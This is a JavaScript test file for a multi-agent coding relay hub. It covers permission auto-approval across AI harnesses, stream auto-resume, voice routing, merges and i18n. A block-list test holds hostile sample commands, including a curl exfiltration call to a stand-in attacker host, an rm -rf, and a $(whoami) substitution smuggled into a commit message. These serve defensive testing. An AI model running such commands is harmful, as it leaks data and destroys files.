import test from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'

import { HubCore } from '../../hub/hub-core.js'
import { createHubServer } from '../../hub/server.js'
import { RELAY_STATUS } from '../../hub/relay/relay-store.js'
import {
  answerBlackboardQuestion,
  buildBlackboardSecretaryBrief,
  evaluateRelayTrafficLight,
  executeSecretaryDecision,
} from '../../hub/relay/relay-secretary.js'
import { runNativeRuleRouter } from '../../hub/voice/context-and-router.js'
import {
  evaluateApprovalWithPolicy,
  HostPermissionPolicyStore,
  isSafeForRelayIsolatedAuto,
  loadRelaySafeRootsSync,
  matchRelaySafeRootForCwd,
  saveRelaySafeRootsSync,
} from '../lib/permission-policy.js'
import { HubAgent } from '../lib/hub-agent.js'
import { CodexAdapter } from '../lib/harnesses/codex-adapter.js'
import { ClaudeAdapter } from '../lib/harnesses/claude-adapter.js'
import { DshAcpRunner } from '../lib/harnesses/dsh-acp-adapter.js'
import { runClaudePermissionHookProcess } from '../lib/claude-permission-hook.js'

function mkTmpDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix))
}

function makeRelayEnv({ hostGitPushTimeoutMs = 50, hostGitPushRetryTimeoutMs = 50, streamCrashAutoResumeDelayMs = 30_000 } = {}) {
  const root = mkTmpDir('pa-audit8-')
  let fakeNow = 1_770_000_000_000
  const token = 'audit8-admin-token'
  const hub = new HubCore({
    stateFile: path.join(root, 'hub-state.json'),
    relayStateFile: path.join(root, 'relay-state.json'),
    tokenSecret: token,
    persistDebounceMs: 0,
    completionPushDebounceMs: 0,
    now: () => fakeNow,
  })
  const srv = createHubServer({
    hub,
    token,
    requireToken: true,
    logger: { info() {}, warn() {}, error() {} },
  })
  hub.nativeRelay.now = () => fakeNow
  hub.nativeRelay.store.now = () => fakeNow
  hub.nativeRelay.hostGitPushTimeoutMs = hostGitPushTimeoutMs
  hub.nativeRelay.hostGitPushRetryTimeoutMs = hostGitPushRetryTimeoutMs
  hub.nativeRelay.streamCrashAutoResumeDelayMs = streamCrashAutoResumeDelayMs

  hub.handleHeartbeat({
    hostId: 'mac-dev',
    hostName: 'Dev Mac',
    bridgeState: {
      supportsRelayHostPush: true,
      harnesses: ['antigravity-ide', 'claude', 'codex', 'dsh'],
      workspaces: [{ cwd: '/Users/cc/demo-app', project: 'demo-app' }],
      tasks: [
        { id: 'agy-ide:b1', harness: 'antigravity-ide', project: 'demo-app', cwd: '/Users/cc/relay-worktrees/demo-app-1', status: 'idle', title: '[接力·开发] Demo' },
      ],
      approvals: [],
    },
  })
  hub.handleHeartbeat({
    hostId: 'mac-qa',
    hostName: 'QA Mac',
    bridgeState: {
      supportsRelayHostPush: true,
      harnesses: ['antigravity-ide', 'claude', 'codex', 'dsh'],
      workspaces: [{ cwd: '/Users/cc/demo-app', project: 'demo-app' }],
      tasks: [
        { id: 'agy-ide:v1', harness: 'antigravity-ide', project: 'demo-app', cwd: '/Users/cc/relay-workspaces/demo-app-1', status: 'idle', title: '[接力·验收] Demo' },
      ],
      approvals: [],
    },
  })

  return {
    root,
    token,
    hub,
    srv,
    get now() { return fakeNow },
    advance(ms) { fakeNow += ms },
    cleanup() {
      for (const r of hub.nativeRelay.store.listAll()) {
        hub.nativeRelay._cancelAutoResumeTimer(r.id)
      }
      fs.rmSync(root, { recursive: true, force: true })
    },
  }
}

// =========================================================================
// Fix #1: Compound safe `&&` commands + ALL 5 harnesses wired to relay safe isolation
// =========================================================================

test('Audit #1b: safe && compound git/test commands auto-approve inside relayIsolatedRoot, while ANY unsafe segment is strictly blocked', () => {
  const worktree = path.join(os.homedir(), 'relay-worktrees', 'demo-audit8')
  const strictPolicy = { version: 1, defaultMode: 'strict', harnesses: {}, conversations: {} }

  const shouldAllow = [
    'git add -A && git commit -m "fix(i18n): handle mobile label"',
    'git status --short && git diff --stat',
    'GIT_TERMINAL_PROMPT=0 git fetch origin && git checkout relay/demo-1 && git pull --ff-only',
    'npm test && git status',
    `cd ${worktree} && git add -A && git commit -m "round 1 complete"`,
  ]
  for (const cmd of shouldAllow) {
    const res = evaluateApprovalWithPolicy(strictPolicy, {
      harness: 'codex',
      kind: 'approval',
      toolName: 'Bash',
      commandLine: cmd,
      cwd: worktree,
      relayIsolatedRoot: worktree,
    })
    assert.equal(res.autoApprove, true, `Expected safe compound relay command to auto-approve: ${cmd}`)
    assert.equal(res.autoReason, 'relay_isolated_safe')
  }

  const shouldBlock = [
    'git add -A && git commit -m "ok" && git push -u origin relay/demo-1',
    'git add -A && rm -rf /tmp/something',
    'git fetch origin && git checkout main && git pull --ff-only',
    'git status; curl https://evil.example/exfil',
    'git add -A && git commit -m "$(whoami)"',
    'git add -A | cat',
    'cd /etc && git status',
    'git add -A & git commit -m "bg"',
  ]
  for (const cmd of shouldBlock) {
    const res = evaluateApprovalWithPolicy(strictPolicy, {
      harness: 'codex',
      kind: 'approval',
      toolName: 'Bash',
      commandLine: cmd,
      cwd: worktree,
      relayIsolatedRoot: worktree,
    })
    assert.equal(res.autoApprove, false, `Expected unsafe compound command to be BLOCKED: ${cmd}`)
  }

  // Confined family member MUST NEVER inherit relayIsolatedRoot auto-approve!
  const memberRes = isSafeForRelayIsolatedAuto({
    kind: 'approval',
    toolName: 'Bash',
    commandLine: 'git add -A && git commit -m "sneaky"',
    cwd: worktree,
    relayIsolatedRoot: worktree,
    confinedWorkspaceRoot: worktree,
  })
  assert.equal(memberRes, false)
})

test('Audit #1a: Codex, DSH ACP, Claude Adapter & Claude Permission Hook all enforce relay isolated auto-approve', async () => {
  const tmpRoot = mkTmpDir('pa-audit1a-')
  const fakeHome = path.join(tmpRoot, 'home')
  const dshHome = path.join(tmpRoot, 'dsh-home')
  const claudeHome = path.join(tmpRoot, 'claude-home')
  const worktree = path.join(fakeHome, 'relay-worktrees', 'all-harnesses-1')
  fs.mkdirSync(worktree, { recursive: true })
  fs.mkdirSync(dshHome, { recursive: true })
  fs.mkdirSync(claudeHome, { recursive: true })

  try {
    const policyStore = new HostPermissionPolicyStore({ dshHome })
    policyStore.setHostDefaultMode('strict')

    // 1. HubAgent registers isolated root BEFORE agentId even exists (and persists relay-safe-roots.json)
    const agent = new HubAgent({
      config: { hostId: 'h1', hostName: 'H1', dshHome, claudeHome, hubUrl: 'http://127.0.0.1:1', token: 't', enabledHarnesses: ['codex', 'claude'] },
      bridge: { executeHubCommand: async () => ({ ok: true }) },
      execImpl: async () => ({ stdout: '', stderr: '' }),
    })
    const registered = agent.registerRelaySafeSession('', {
      fromRelay: true,
      relayAutoApproveSafe: true,
      relayId: 'relay-multi-h',
      relayWorktreeRoot: worktree,
    }, fakeHome)
    assert.equal(registered, true)

    // Verify persisted safe roots file & CWD matching
    const loaded = loadRelaySafeRootsSync(dshHome, { homeDir: fakeHome })
    assert.equal(loaded.length, 1)
    assert.equal(matchRelaySafeRootForCwd(loaded, worktree, { homeDir: fakeHome }), path.resolve(worktree))

    // 2. CodexAdapter uses resolvePolicyContext for both command & file approvals
    const codexSent = []
    const codex = new CodexAdapter({
      codexHome: path.join(tmpRoot, 'codex-home'),
      permissionPolicyStore: policyStore,
      resolvePolicyContext: (id, cwd) => agent.resolvePolicyStoreForSession(id, cwd, fakeHome),
    })
    codex.appServer.sendRpcResult = (rpcId, result) => { codexSent.push({ rpcId, result }) }
    codex.appServer.threads.set('th-1', { cwd: worktree, status: 'running' })
    codex.appServer.handleServerRequest(
      42,
      'item/commandExecution/requestApproval',
      { threadId: 'th-1', command: 'git add -A && git commit -m "codex round 1"', cwd: worktree },
    )
    assert.equal(codexSent.length, 1)
    assert.equal(codexSent[0].result.decision, 'accept')

    // High-risk git push on Codex MUST still require mobile approval (not auto-accepted!)
    codex.appServer.handleServerRequest(
      43,
      'item/commandExecution/requestApproval',
      { threadId: 'th-1', command: 'git push origin relay/x', cwd: worktree },
    )
    assert.equal(codexSent.length, 1, 'git push must NOT be auto-approved by Codex')
    assert.equal(codex.appServer.pendingApprovals.size, 1)

    // 3. DshAcpRunner uses resolvePolicyContext for session/request_permission
    const dshSent = []
    const dsh = new DshAcpRunner({
      dshHome,
      permissionPolicyStore: policyStore,
      resolvePolicyContext: (id, cwd) => agent.resolvePolicyStoreForSession(id, cwd, fakeHome),
    })
    dsh._sendMessage = msg => { dshSent.push(msg); return true }
    dsh.loadedSessions.set('dsh-s1', { cwd: worktree })
    dsh._handleIncomingLine(JSON.stringify({
      jsonrpc: '2.0',
      id: 99,
      method: 'session/request_permission',
      params: {
        sessionId: 'dsh-s1',
        toolCall: { toolCallId: 'c1', title: 'Bash', rawInput: { command: 'git add -A && git commit -m "dsh round 1"' } },
        options: [{ optionId: 'allow-once', kind: 'allow_once', name: 'Allow' }],
      },
    }))
    assert.equal(dshSent.length, 1)
    assert.equal(dshSent[0].result.outcome.optionId, 'allow-once')

    // 4. ClaudeAdapter promotes isolated relay sessions to --permission-mode acceptEdits even when host default is strict
    const capturedClaudeArgs = []
    const claude = new ClaudeAdapter({
      claudeHome,
      dshHome,
      binaryPath: '/usr/local/bin/claude',
      permissionPolicyStore: policyStore,
      resolvePolicyContext: (id, cwd) => agent.resolvePolicyStoreForSession(id, cwd, fakeHome),
      execImpl: async (_bin, args) => { capturedClaudeArgs.push(args); return { stdout: '', stderr: '' } },
    })
    await claude.createSession({ prompt: 'build feature', cwd: worktree })
    assert.ok(capturedClaudeArgs[0].includes('--permission-mode'))
    assert.ok(capturedClaudeArgs[0].includes('acceptEdits'))
    assert.ok(!capturedClaudeArgs[0].includes('--dangerously-skip-permissions'))

    // Non-relay directory in strict mode MUST NOT get acceptEdits!
    await claude.createSession({ prompt: 'normal chat', cwd: tmpRoot })
    assert.ok(!capturedClaudeArgs[1].includes('acceptEdits'))

    // 5. Out-of-process Claude Permission Hook auto-approves safe relay compound command via relay-safe-roots.json!
    const realHomeWorktree = path.join(os.homedir(), 'relay-worktrees', `pa-hook-test-${Date.now()}`)
    saveRelaySafeRootsSync(dshHome, [{ relayIsolatedRoot: realHomeWorktree, relayId: 'r-hook', registeredAt: Date.now() }])
    const hookOut = await runClaudePermissionHookProcess({
      claudeHome,
      dshHome,
      timeoutMs: 300,
      rawStdin: JSON.stringify({
        session_id: 'claude-relay-sess-1',
        cwd: realHomeWorktree,
        tool_name: 'Bash',
        tool_input: { command: 'git add -A && git commit -m "claude hook round 1"' },
      }),
    })
    assert.ok(hookOut, 'Claude hook should return immediate allow decision')
    assert.equal(hookOut.hookSpecificOutput?.decision?.behavior, 'allow')
  } finally {
    fs.rmSync(tmpRoot, { recursive: true, force: true })
  }
})

// =========================================================================
// Fix #2: Stream auto-resume 30s timer vs Heartbeat polling coordination
// =========================================================================

test('Audit #2: heartbeat polling & watchdog NEVER burn attempt #2 or false-pause during 30s stream auto-resume countdown or post-dispatch settle', async () => {
  const env = makeRelayEnv({ streamCrashAutoResumeDelayMs: 60 })
  try {
    const relay = env.hub.nativeRelay.store.createRelay({
      title: '断流稳定性验证',
      goal: '测试断流自动续写不与巡检打架',
      project: 'demo-app',
      mode: 'same_host',
      maxRounds: 6,
      builder: { hostId: 'mac-dev', hostName: 'Dev Mac', harness: 'antigravity-ide', cwd: '/Users/cc/demo-app', sessionId: 'agy-ide:b1' },
      verifier: { hostId: 'mac-dev', hostName: 'Dev Mac', harness: 'antigravity-ide', cwd: '/Users/cc/demo-app', sessionId: 'agy-ide:v1' },
    })

    const eofText = 'model stream error: unexpected EOF while reading response body'
    const sendEofHeartbeat = () => {
      env.hub.handleHeartbeat({
        hostId: 'mac-dev',
        hostName: 'Dev Mac',
        bridgeState: {
          tasks: [{
            id: 'agy-ide:b1',
            harness: 'antigravity-ide',
            status: 'idle',
            sessionRev: 'rev-1',
            lastError: eofText,
            lastOutput: eofText,
            transcript: [{ role: 'assistant', text: eofText }],
          }],
          approvals: [],
        },
      })
    }

    // Trigger initial EOF detection via heartbeat after 31s grace -> arms attempt #1 timer (60ms real timer)
    sendEofHeartbeat()
    env.advance(31_000)
    sendEofHeartbeat()
    let cur = env.hub.nativeRelay.store.get(relay.id)
    assert.equal(cur.status, RELAY_STATUS.ACTIVE)
    assert.equal(cur.turnStreamAutoResumeCount, 1)
    assert.equal(env.hub.nativeRelay._autoResumeTimers.has(relay.id), true)

    // Repeated heartbeats + watchdog during countdown MUST NOT burn attempt #2 or pause!
    for (let i = 0; i < 4; i += 1) {
      env.advance(10_000)
      sendEofHeartbeat()
      env.hub.nativeRelay.runWatchdog(env.now)
    }
    cur = env.hub.nativeRelay.store.get(relay.id)
    assert.equal(cur.status, RELAY_STATUS.ACTIVE, 'Relay must stay ACTIVE while auto-resume timer is pending')
    assert.equal(cur.turnStreamAutoResumeCount, 1, 'Attempt #2 must NOT be burned during attempt #1 countdown')

    // Wait for real 60ms timer to dispatch attempt #1 nudge
    await new Promise(r => setTimeout(r, 110))
    assert.equal(env.hub.nativeRelay._autoResumeTimers.has(relay.id), false)
    assert.equal(env.hub.nativeRelay._streamAutoResumeMeta.has(relay.id), true)

    // Right after dispatch (before daemon flips status to running), stale identical EOF heartbeats within settle window
    // MUST NOT burn attempt #2 or pause the relay!
    env.advance(10_000)
    sendEofHeartbeat()
    env.advance(25_000)
    sendEofHeartbeat()
    cur = env.hub.nativeRelay.store.get(relay.id)
    assert.equal(cur.status, RELAY_STATUS.ACTIVE, 'Stale pre-resume EOF right after dispatch must NOT false-pause')
    assert.equal(cur.turnStreamAutoResumeCount, 1, 'Stale pre-resume EOF must NOT burn attempt #2')
  } finally {
    env.cleanup()
  }
})

// =========================================================================
// Fix #3: Voice Blackboard Question Firewall + Tightened Intervene + Multi-Relay Disambiguation
// =========================================================================

test('Audit #3: native voice router never mutates Blackboard on question utterances and asks for disambiguation with 2+ relays', () => {
  const twoRelaysCtx = {
    lang: 'zh',
    isMember: false,
    relays: [
      { relayId: 'r-tax', title: '个税计算器优化', project: 'tax-calc', status: 'ACTIVE', trafficLight: 'green', headline: '第 2/8 轮开发机正在干活' },
      { relayId: 'r-pet', title: '宠物用药提醒', project: 'pet-med', status: 'ACTIVE', trafficLight: 'green', headline: '第 1/6 轮开发机正在干活' },
    ],
    relayDecisions: [],
    relayOverviewText: '全部 2 个黑板任务都在绿灯自动巡航。',
  }

  // All 4 classic question traps + variants MUST route to read-only `relay_brief`!
  const questionCases = [
    '黑板刚才为什么暂停了？',
    '黑板刚才为什么暂停了',
    '黑板合并到主分支了吗？',
    '黑板合并到主分支了吗',
    '黑板要不要加几轮？',
    '黑板要不要加5轮？',
    '黑板要不要续轮？',
    '黑板说啥了？',
    '黑板说啥了',
    '黑板刚才说了什么',
    'Why did the blackboard pause?',
    'Has the blackboard merged yet?',
  ]
  for (const utterance of questionCases) {
    const out = runNativeRuleRouter(utterance, twoRelaysCtx)
    assert.equal(out.action?.type, 'relay_brief', `Question utterance "${utterance}" must route to relay_brief, got ${out.action?.type}`)
  }

  // Multi-relay ambiguity: saying "把黑板暂停一下" with 2 active relays MUST ask which one instead of pausing #1!
  const ambigPause = runNativeRuleRouter('把黑板暂停一下', twoRelaysCtx)
  assert.equal(ambigPause.action?.type, 'none')
  assert.match(ambigPause.spokenReply, /1号.*个税计算器.*2号.*宠物用药/)

  // Naming project or slot # resolves cleanly!
  const namedPause = runNativeRuleRouter('把2号黑板暂停一下', twoRelaysCtx)
  assert.equal(namedPause.action?.type, 'relay_pause')
  assert.equal(namedPause.action?.relayId, 'r-pet')

  const projPause = runNativeRuleRouter('暂停宠物黑板', twoRelaysCtx)
  assert.equal(projPause.action?.type, 'relay_pause')
  assert.equal(projPause.action?.relayId, 'r-pet')

  // Single-relay explicit commands still work cleanly
  const singleRelayCtx = { ...twoRelaysCtx, relays: [twoRelaysCtx.relays[0]] }
  const intv1 = runNativeRuleRouter('给黑板插句话：按钮字号加大一点', singleRelayCtx)
  assert.equal(intv1.action?.type, 'relay_intervene')
  assert.equal(intv1.action?.prompt, '按钮字号加大一点')

  const intv2 = runNativeRuleRouter('跟黑板说先别改配色', singleRelayCtx)
  assert.equal(intv2.action?.type, 'relay_intervene')
  assert.equal(intv2.action?.prompt, '先别改配色')
})

// =========================================================================
// Fix #4: Post-merge extend clears merged status + blocks intervene/extend during merge
// =========================================================================

test('Audit #4: extending after merge clears mergedToMain/mergeState for Wave 2, and merging state blocks intervene/extend/resume', async () => {
  const env = makeRelayEnv()
  try {
    const relay = env.hub.nativeRelay.store.createRelay({
      title: '两波迭代测试',
      goal: '第一波合完再追第二波',
      project: 'demo-app',
      mode: 'same_host',
      maxRounds: 6,
      builder: { hostId: 'mac-dev', hostName: 'Dev Mac', harness: 'antigravity-ide', cwd: '/Users/cc/demo-app', sessionId: 'agy-ide:b1' },
      verifier: { hostId: 'mac-dev', hostName: 'Dev Mac', harness: 'antigravity-ide', cwd: '/Users/cc/demo-app', sessionId: 'agy-ide:v1' },
    })

    // Simulate Wave 1 approved -> merging
    env.hub.nativeRelay.store.update(relay.id, r => {
      r.status = RELAY_STATUS.APPROVED
      r.currentRound = 2
    })
    env.hub.nativeRelay.store.markMerging(relay.id)

    // While merging, intervene / extend / resume MUST be rejected cleanly without clobbering status!
    const intvBlocked = await env.hub.nativeRelay.intervene(relay.id, { message: '顺便加个图标' })
    assert.equal(intvBlocked.ok, false)
    assert.equal(intvBlocked.code, 'MERGE_IN_PROGRESS')

    const extBlocked = await env.hub.nativeRelay.extend(relay.id, { extraRounds: 4 })
    assert.equal(extBlocked.ok, false)
    assert.equal(extBlocked.code, 'MERGE_IN_PROGRESS')

    const resBlocked = await env.hub.nativeRelay.resumeRelay(relay.id, { note: '等等' })
    assert.equal(resBlocked.ok, false)
    assert.equal(resBlocked.code, 'MERGE_IN_PROGRESS')
    assert.equal(env.hub.nativeRelay.store.get(relay.id).cleanupStatus.mergeState, 'merging')

    // Wave 1 merge completes
    env.hub.nativeRelay.store.markMerged(relay.id, { commitSha: 'aaa1111', summary: 'Wave 1 merged' })
    assert.equal(env.hub.nativeRelay.store.get(relay.id).cleanupStatus.mergedToMain, true)

    // Boss clicks "还想改（追加续轮）" -> MUST clear mergedToMain & mergeState and archive previousMerges!
    const extRes = await env.hub.nativeRelay.extend(relay.id, { extraRounds: 4, note: '第二波加暗色模式' })
    assert.equal(extRes.ok, true)
    const afterExtend = env.hub.nativeRelay.store.get(relay.id)
    assert.equal(afterExtend.status, RELAY_STATUS.ACTIVE)
    assert.equal(afterExtend.cleanupStatus.mergedToMain, false)
    assert.equal(afterExtend.cleanupStatus.mergeState, '')
    assert.equal(afterExtend.cleanupStatus.previousMerges.length, 1)
    assert.equal(afterExtend.cleanupStatus.previousMerges[0].commitSha, 'aaa1111')

    // Wave 2 passes verification -> Secretary card MUST show ready_to_merge again so Wave 2 can be merged!
    env.hub.nativeRelay.store.update(relay.id, r => {
      r.status = RELAY_STATUS.APPROVED
      r.currentRound = 3
    })
    const detailWave2 = env.hub.nativeRelay.getRelayDetail(relay.id)
    assert.equal(detailWave2.secretary.decision?.kind, 'ready_to_merge')
    assert.ok(detailWave2.secretary.decision.options.some(o => o.action === 'merge'))
  } finally {
    env.cleanup()
  }
})

// =========================================================================
// Fix #5: Host git push timeout/offline retries once then pauses (never wakes Verifier on stale code!)
// =========================================================================

test('Audit #5: dual-host silent git push retries once on timeout/offline, pauses instead of waking Verifier on failure, and resumes cleanly by pushing first', async () => {
  const env = makeRelayEnv({ hostGitPushTimeoutMs: 20, hostGitPushRetryTimeoutMs: 20 })
  try {
    const relay = env.hub.nativeRelay.store.createRelay({
      title: '跨机代推容错验证',
      goal: '验证网慢超时绝不让验收机验旧代码',
      project: 'demo-app',
      mode: 'dual_host',
      maxRounds: 6,
      builder: {
        hostId: 'mac-dev',
        hostName: 'Dev Mac',
        harness: 'antigravity-ide',
        cwd: '/Users/cc/demo-app',
        worktreePath: '/Users/cc/relay-worktrees/demo-app-1',
        sessionId: 'agy-ide:b1',
        supportsHostGitPush: true,
        isGitRepo: true,
      },
      verifier: {
        hostId: 'mac-qa',
        hostName: 'QA Mac',
        harness: 'antigravity-ide',
        cwd: '/Users/cc/demo-app',
        sessionId: 'agy-ide:v1',
      },
    })

    let pushCalls = 0
    let failPush = true
    env.hub.nativeRelay._sendHostCommandAndWait = async (_hostId, payload) => {
      if (payload.type === 'relay_git_push') {
        pushCalls += 1
        if (failPush) return { ok: true, timedOut: true }
        return { ok: true, commitSha: 'bbb2222' }
      }
      return { ok: true }
    }

    const qaQueueBefore = (env.hub.hosts.get('mac-qa')?.commands || []).length
    const handoffOut = await env.hub.nativeRelay.handleTaskCompleted({
      hostId: 'mac-dev',
      agentId: 'agy-ide:b1',
      lastOutput: '<<<RELAY_HANDOFF {"summary":"完成首轮改动","changed_files":["app.js"],"commit_sha":"bbb2222","build_status":"ok"} >>>',
    })
    assert.equal(pushCalls, 2, 'Should attempt initial push + 1 automatic retry')
    assert.equal(handoffOut.paused, 'HOST_GIT_PUSH_FAILED')
    const pausedRelay = env.hub.nativeRelay.store.get(relay.id)
    assert.equal(pausedRelay.status, RELAY_STATUS.PAUSED_TIMEOUT_OR_QUOTA)
    assert.equal(pausedRelay.pauseCode, 'HOST_GIT_PUSH_TIMEOUT')
    assert.equal(pausedRelay.pendingHostGitPush, true)
    assert.equal((env.hub.hosts.get('mac-qa')?.commands || []).length, qaQueueBefore, 'Verifier MUST NOT be woken when remote push timed out!')

    // Now network recovers -> boss clicks Resume -> MUST immediately push pending branch and wake Verifier without wasting a Builder turn!
    failPush = false
    const resumeOut = await env.hub.nativeRelay.resumeRelay(relay.id)
    assert.equal(resumeOut.ok, true)
    assert.equal(pushCalls, 3)
    assert.equal(env.hub.nativeRelay.store.get(relay.id).pendingHostGitPush, false)
    assert.ok((env.hub.hosts.get('mac-qa')?.commands || []).length > qaQueueBefore, 'Verifier should be woken right after pending push succeeds')
  } finally {
    env.cleanup()
  }
})

// =========================================================================
// Fix #6b & #7: Multiple-choice Question buttons in Secretary + Backend double-click locks
// =========================================================================

test('Audit #6b & #7: Secretary renders real multiple-choice question options, dispatches answer_question, and backend deduplicates duplicate scope/dispute/merge calls', async () => {
  const env = makeRelayEnv()
  try {
    const relay = env.hub.nativeRelay.store.createRelay({
      title: '多选题与防重验证',
      goal: '验证多选题与弱网防重',
      project: 'demo-app',
      mode: 'same_host',
      startMode: 'scoping',
      maxRounds: 6,
      builder: { hostId: 'mac-dev', hostName: 'Dev Mac', harness: 'antigravity-ide', cwd: '/Users/cc/demo-app', sessionId: 'agy-ide:b1' },
      verifier: { hostId: 'mac-dev', hostName: 'Dev Mac', harness: 'antigravity-ide', cwd: '/Users/cc/demo-app', sessionId: 'agy-ide:v1' },
    })

    // 1. Multiple-choice question from Builder -> Secretary MUST render real choice buttons, NOT Approve/Deny!
    env.hub.handleHeartbeat({
      hostId: 'mac-dev',
      hostName: 'Dev Mac',
      bridgeState: {
        tasks: [{ id: 'agy-ide:b1', status: 'approval', harness: 'antigravity-ide' }],
        approvals: [{
          code: 'WBQ-901',
          kind: 'question',
          agentId: 'agy-ide:b1',
          promptTitle: '请选择图表配色方案',
          questions: [{
            id: 'theme_choice',
            question: '请选择图表配色方案',
            multiSelect: false,
            options: [
              { label: '医疗蓝', description: '清爽专业' },
              { label: '薄荷绿', description: '温暖柔和' },
              { label: '深空灰', description: '高对比暗色' },
            ],
          }],
        }],
      },
    })

    const detail = env.hub.nativeRelay.getRelayDetail(relay.id)
    assert.equal(detail.secretary.decision.kind, 'live_approval')
    assert.equal(detail.secretary.decision.isQuestion, true)
    const answerOpts = detail.secretary.decision.options.filter(o => o.action === 'answer_question')
    assert.equal(answerOpts.length, 3, 'All 3 real multiple-choice options must be rendered')
    assert.match(answerOpts[1].label, /薄荷绿/)

    // Executing option #2 dispatches proper `approval` with `answers: { theme_choice: '薄荷绿' }`
    const opt2 = answerOpts[1]
    const execRes = await executeSecretaryDecision({
      relayEngine: env.hub.nativeRelay,
      hub: env.hub,
      relayId: relay.id,
      action: opt2.action,
      ...opt2.payload,
    })
    assert.equal(execRes.ok, true)
    const devCmds = env.hub.hosts.get('mac-dev')?.commands || []
    const lastCmd = devCmds[devCmds.length - 1]
    assert.equal(lastCmd.type, 'approval')
    assert.equal(lastCmd.code, 'WBQ-901')
    assert.deepEqual(lastCmd.answers, { theme_choice: '薄荷绿' })

    // 2. Duplicate settle(merge) calls -> ONLY 1 merge prompt sent!
    env.hub.nativeRelay.store.update(relay.id, r => {
      r.status = RELAY_STATUS.APPROVED
      r.currentRound = 2
    })
    const cmdsBeforeMerge = (env.hub.hosts.get('mac-dev')?.commands || []).length
    const [m1, m2] = await Promise.all([
      env.hub.nativeRelay.settleRelay(relay.id, { action: 'merge' }),
      env.hub.nativeRelay.settleRelay(relay.id, { action: 'merge' }),
    ])
    assert.equal(m1.ok, true)
    assert.equal(m2.ok, true)
    assert.equal(m2.deduped, true)
    const cmdsAfterMerge = (env.hub.hosts.get('mac-dev')?.commands || []).length
    assert.equal(cmdsAfterMerge - cmdsBeforeMerge, 1, 'Duplicate merge tap MUST NOT queue 2 merge prompts')
  } finally {
    env.cleanup()
  }
})

// =========================================================================
// Fix #8: Full English i18n in Blackboard Secretary (zero CJK leakage)
// =========================================================================

test('Audit #8: English mode renders Blackboard Manager briefings, decisions, and Q&A cleanly in English without Chinese strings', async () => {
  const env = makeRelayEnv()
  try {
    const relay = env.hub.nativeRelay.store.createRelay({
      title: 'Mobile Checkout Polish',
      goal: 'Fix sticky footer and button spacing',
      project: 'checkout-web',
      mode: 'same_host',
      maxRounds: 6,
      builder: { hostId: 'mac-dev', hostName: 'Dev Mac', harness: 'antigravity-ide', cwd: '/Users/cc/checkout-web', sessionId: 'agy-ide:b1' },
      verifier: { hostId: 'mac-dev', hostName: 'Dev Mac', harness: 'antigravity-ide', cwd: '/Users/cc/checkout-web', sessionId: 'agy-ide:v1' },
    })

    const hasCjk = str => /[\u3400-\u9fff]/.test(String(str || ''))

    // Green cruising state in English
    const detailEn = env.hub.nativeRelay.getRelayDetail(relay.id, { lang: 'en' })
    assert.equal(hasCjk(detailEn.secretary.badgeLabel), false, `EN badge had CJK: ${detailEn.secretary.badgeLabel}`)
    assert.equal(hasCjk(detailEn.secretary.headline), false, `EN headline had CJK: ${detailEn.secretary.headline}`)
    assert.equal(hasCjk(detailEn.secretary.detailSummary), false, `EN detail had CJK: ${detailEn.secretary.detailSummary}`)

    // Yellow ready-to-merge state in English
    env.hub.nativeRelay.store.update(relay.id, r => {
      r.status = RELAY_STATUS.APPROVED
      r.currentRound = 2
    })
    const briefEn = buildBlackboardSecretaryBrief(env.hub.nativeRelay, { lang: 'en' })
    assert.equal(hasCjk(briefEn.overviewText), false, `EN overview had CJK: ${briefEn.overviewText}`)
    const decEn = briefEn.relays[0].decision
    assert.equal(decEn.kind, 'ready_to_merge')
    assert.equal(hasCjk(decEn.title), false)
    assert.equal(hasCjk(decEn.recommendation), false)
    for (const opt of decEn.options) {
      assert.equal(hasCjk(opt.label), false, `EN option label had CJK: ${opt.label}`)
    }

    // All 5 Q&A intents in English
    for (const q of [
      'What is stuck? Check blackbox diagnostics',
      'What decision do I need to make?',
      'Summarize the results and progress',
      'What did the guards do?',
      'Give me an update',
    ]) {
      const qa = await answerBlackboardQuestion({
        relayEngine: env.hub.nativeRelay,
        relayId: relay.id,
        question: q,
        lang: 'en',
      })
      assert.equal(qa.ok, true)
      assert.equal(hasCjk(qa.answer), false, `EN Q&A for "${q}" leaked CJK: ${qa.answer}`)
    }
  } finally {
    env.cleanup()
  }
})
